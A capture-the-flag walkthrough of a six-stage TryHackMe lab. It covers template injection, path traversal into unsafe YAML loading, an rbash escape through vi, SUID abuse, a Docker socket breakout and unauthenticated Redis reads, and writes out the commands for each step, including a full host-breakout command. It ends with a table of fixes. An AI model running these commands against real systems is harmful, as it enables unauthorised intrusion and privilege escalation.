# TryHackMe Advent of Cyber 2026 — Side Quest 6: The Matryoshka

**A walkthrough: a decoy telemetry node, Server-Side Template Injection, a poisoned ingest pipeline, a leaky restricted shell, a mounted Docker socket, and a lone Redis box — six flags, six layers of the same nesting doll.**

> Written up for educational purposes after completing the room on an authorised TryHackMe target. Flag values are intentionally omitted, in line with the room's write-up policy. Every technique, tool, and command needed to reproduce the solve is included.

## Scenario

Cypher Creek's "telemetry node" is actually the ransomware crew's staging server, dressed up as civic infrastructure. Scan it and you get noise everywhere: dozens of open ports, several of them decoys pretending to be standard services. Underneath, a real pipeline is running — a public portal, an FTP dropbox, a Collector, a Builder, an SSH gateway, a deployment runner, and a Redis cache — all chained together, plus one isolated Redis service that holds a side flag of its own. The job is to work inward through each layer until you reach the protected data at the center.

## Solve path overview

| # | Flag objective | Technique |
|---|-----------------|-----------|
| 1 | Through the first wall | Server-Side Template Injection (SSTI) on the Operator Portal |
| 2 | Feed the stream and see what it builds | FTP upload → path traversal into the Builder's manifest directory → unsafe YAML deserialization |
| 3 | A shell that isn't a shell | Escape a restricted shell (`rbash`) via `vi`, then abuse a SUID helper binary |
| 4 | Out of the box | Abuse an exposed deployment-runner API with a host filesystem mount |
| 5 | Past the last wall | Reach an exposed Docker socket from inside a container to break out to the host |
| 6 | The one service standing all alone | Enumerate and read keys from an unauthenticated Redis instance |

---

## 1. Setup

Start the TryHackMe machine and note your target IP (yours will differ from any example below):

```bash
mkdir -p ~/SQ6-Matryoshka
cd ~/SQ6-Matryoshka
export TARGET="YOUR_TARGET_IP"
```

## 2. Reconnaissance

Run a full TCP port scan — the box deliberately exposes an unusually large number of ports, many of them decoys:

```bash
nmap -Pn -p- -T4 -oN full-scan.txt "$TARGET"
```

This turns up well over 200 open ports. Don't assume the common ones (22/80/443) are where the action is — check what's actually behind each port rather than trusting the number. Follow up on anything unusual with service/version detection and a manual look in the browser or with `curl`:

```bash
nmap -sV -p <interesting_ports> -oN service-scan.txt "$TARGET"
curl -s http://$TARGET:<port>/
```

One port stands out as an "Operator Portal" web application — this is the entry point for Flag 1.

## 3. Flag 1 — Operator Portal (SSTI)

The portal has a status endpoint that takes a `node` parameter and reflects it back, e.g.:

```
http://TARGET_IP:<portal_port>/status?node=test
```

**Test for template injection** with a harmless arithmetic payload:

```bash
curl -G --data-urlencode 'node={{7*7}}' "http://$TARGET:<portal_port>/status"
```

If the response evaluates the expression (returns `49` instead of echoing `{{7*7}}` literally), the backend is rendering user input through a template engine (Jinja2, in this case) without sandboxing — classic SSTI.

From there, escalate the payload toward command execution using a standard Jinja2 SSTI-to-RCE chain (walk the Python object graph via `__class__.__mro__` / `__globals__` to reach `os.popen` or `subprocess`), delivered the same way via `--data-urlencode`.

Once you have code execution in the Portal's container, enumerate the filesystem for configuration that reveals the rest of the pipeline:

```bash
cat /etc/relay/pipeline.conf
```

This file lists the other internal services (FTP dropbox, Collector, Builder, etc.), confirming the Portal is just the front door of a larger system.

**Find Flag 1:** inspect the Portal application's own directory for a local flag file once you have execution inside its container.

## 4. Flag 2 — FTP → Collector → Builder (path traversal + unsafe YAML)

**Understand the pipeline:**

```
FTP upload (.log) → Dropbox → Collector (parses/normalizes) → Builder (loads .yml manifests)
```

**Connect to FTP and inspect the expected format:**

```bash
ftp $TARGET
# or
lftp $TARGET
```

Sample telemetry log format:

```
timestamp|source|message
```

Upload a baseline test log to confirm normal behavior and watch for a Collector receipt confirming it was read and normalized.

**Test the `source` field for path traversal.** During testing, nested path-like values behave inconsistently — some are accepted, some aren't, which suggests the `source` field is being used to build a filesystem path without sanitization. Craft a `source` value using `../` traversal (or an absolute-path-like value) so that the normalized output file lands inside the Builder's watched manifest directory instead of its intended location:

```
/ingest/normalized/manifests
```

**Deliver a malicious manifest.** The Builder loads `.yml` files from that directory using an unsafe YAML loader (e.g. PyYAML's `yaml.load`/`unsafe_load` instead of `safe_load`), which can deserialize Python-specific tags into object construction/code execution. Craft a `.yml` payload using a known unsafe-YAML-deserialization gadget (for example, a `!!python/object/apply:os.system` style tag) and get it uploaded, via the traversal above, into the manifests directory so the Builder parses it on its next pass.

**Find Flag 2:** once your YAML payload executes inside the Builder's container, look for the local flag file in the Builder's own application directory (not the Portal's).

## 5. Flag 3 — Restricted shell escape + SUID abuse

Credentials for an SSH gateway are discoverable from the deployment configuration found while investigating the Builder. Connect to the gateway (non-standard port):

```bash
ssh -p <gateway_port> <user>@"$TARGET"
```

You land in `rbash` (restricted bash). Check what's usable:

```bash
echo $PATH
compgen -c   # if allowed
```

`vi` is available. A restricted shell can typically be escaped through an editor that supports shell-out or external command execution, e.g.:

```vim
:set shell=/bin/sh
:shell
```

or

```vim
:!/bin/sh
```

Once in an unrestricted shell, look for SUID binaries, in particular any non-standard ones:

```bash
find / -perm -4000 -type f 2>/dev/null
```

A custom SUID helper (`/usr/local/bin/relay-token` in this room) is the next lead. Inspect its permissions and behavior:

```bash
ls -la /usr/local/bin/relay-token
/usr/local/bin/relay-token
strings /usr/local/bin/relay-token
```

Work out what the helper does and how its elevated privileges can be leveraged (e.g., it may read/print a privileged file, or accept arguments that let it act as a confused deputy).

**Find Flag 3:** investigate what the SUID binary exposes once run with elevated privileges — the flag is retrievable through its output or through what it lets you access.

## 6. Flag 4 — Deployment runner + host mount

From the gateway, enumerate the internal Docker network:

```bash
ip a
ip route
# or, if nmap is available internally:
nmap -Pn -p- <internal_subnet>/24
```

An internal deployment runner service exposes an HTTP API, e.g.:

```
http://172.20.0.2:8000/deploy   (POST)
```

Probe it:

```bash
curl -s http://172.20.0.2:8000/
curl -s -X POST http://172.20.0.2:8000/deploy -d '...'
```

Work out what parameters the `/deploy` endpoint accepts — deployment runners like this typically take a command, script path, or repo reference to execute. Use it to get command execution inside the runner's container.

Once inside, check for a host filesystem mount:

```bash
mount | grep host
ls -la /host
```

If `/host` exposes the underlying host filesystem, you can read/write files outside the container's normal boundary.

**Find Flag 4:** use the `/deploy` API to get execution in the runner container, then use the `/host` mount to reach the flag, which sits outside the runner's own application directory.

## 7. Flag 5 — Exposed Docker socket → host breakout

Still inside the runner (or wherever you landed in step 6), confirm your privilege level inside the container:

```bash
id
```

Being `uid=0` inside the container does **not** mean host root — check for isolation mechanisms:

```bash
cat /proc/self/status | grep -i cap
aa-status 2>/dev/null
cat /proc/self/attr/current 2>/dev/null
```

Look for a mounted Docker socket:

```bash
find / -name docker.sock 2>/dev/null
ls -la /host/run/docker.sock
```

If present, you can talk to the host's Docker daemon from inside the container. With the Docker CLI (or raw API calls via `curl --unix-socket`) pointed at that socket, you can launch a new container with the host filesystem bind-mounted in, giving you a path onto the real host:

```bash
docker -H unix:///host/run/docker.sock run -it --rm -v /:/hostfs <any_local_image> chroot /hostfs sh
```

(If no Docker CLI is available, the same idea can be done with direct HTTP calls to the socket via `curl --unix-socket /host/run/docker.sock http://localhost/...`.)

**Find Flag 5:** once you have a shell on the actual host (not just root-in-container), locate the protected flag file — this is the "vault" the room's narrative refers to.

## 8. Flag 6 — Standalone Redis instance

This flag doesn't depend on the main pipeline chain. From anywhere you have internal network access, scan for Redis:

```bash
nmap -p 6379 172.18.0.0/24
```

Connect and enumerate:

```bash
redis-cli -h 172.18.0.9 DBSIZE
redis-cli -h 172.18.0.9 --scan
```

Retrieve the relevant keys:

```bash
redis-cli -h 172.18.0.9 GET cypher:note
redis-cli -h 172.18.0.9 GET cypher:side_flag
```

**Find Flag 6:** the value stored under the side-flag key is the final flag. The `cypher:note` key is worth reading too — it explains why this Redis instance sits on its own, disconnected from the main chain.

---

## Common problems encountered

- **278 open ports** made it easy to chase decoys — compare actual service responses rather than trusting port numbers.
- **FTP uploads didn't always produce receipts** — some `source` values were silently rejected; comparing accepted vs. rejected nested paths revealed the traversal behavior.
- **The Builder has no direct interface** — it's a background worker, not a web app; its behavior only shows up by feeding it files through the earlier stages.
- **Container root ≠ host root** — confirm with capability/AppArmor checks before assuming privilege, and look specifically for what else the container can reach (mounts, sockets) rather than stopping at `id`.
- **Distractor services** — several open ports lead nowhere; build on confirmed findings (config files, receipts, handle/permission evidence) instead of guessing blindly.

## Root causes & fixes

| Issue | Fix |
|---|---|
| SSTI in the Portal | Never concatenate user input into a template string; use parameterized rendering (`render_template` with variables, not `render_template_string` built from input) |
| Path traversal via the `source` field | Validate/normalize and allowlist destination paths; reject `../` and absolute-path segments |
| Unsafe YAML parsing in the Builder | Use `yaml.safe_load`, never `yaml.load`/`unsafe_load`, on untrusted input |
| Restricted shell escape via `vi` | Remove or restrict shell-out-capable programs from restricted environments |
| Unnecessary SUID binary | Remove SUID bits from custom helpers; drop to least privilege required |
| Deployment API with no auth | Require authentication and strict input validation on any command-executing endpoint |
| Host filesystem mounted into containers | Avoid mounting sensitive host paths into containers; use read-only/minimal mounts where unavoidable |
| Docker socket reachable from a container | Never mount `docker.sock` into a container unless absolutely required, and never alongside untrusted code execution |
| Unauthenticated Redis | Enable `requirepass`/ACLs and restrict network exposure to trusted hosts only |

## Takeaways

- An open port tells you nothing about what's actually behind it — enumerate behavior, not banners.
- A file-processing pipeline is only as safe as its least-validated stage; the Collector trusted input that the Builder shouldn't have.
- Restricted shells and SUID binaries are a package deal — a restriction is only as good as every allowed program and privileged binary behind it.
- "Root" is a container-relative concept; always check isolation (capabilities, AppArmor/SELinux, namespaces) before treating it as host compromise.
- A reachable Docker socket is equivalent to host root — treat it as such when assessing exposure.
- Not every finding needs to chain into the main path; an isolated misconfigured service (Redis here) can stand on its own as a separate vulnerability.

This write-up is based on an authorised TryHackMe lab and is intended for cybersecurity education. Flag values have been deliberately omitted to encourage independent learning.
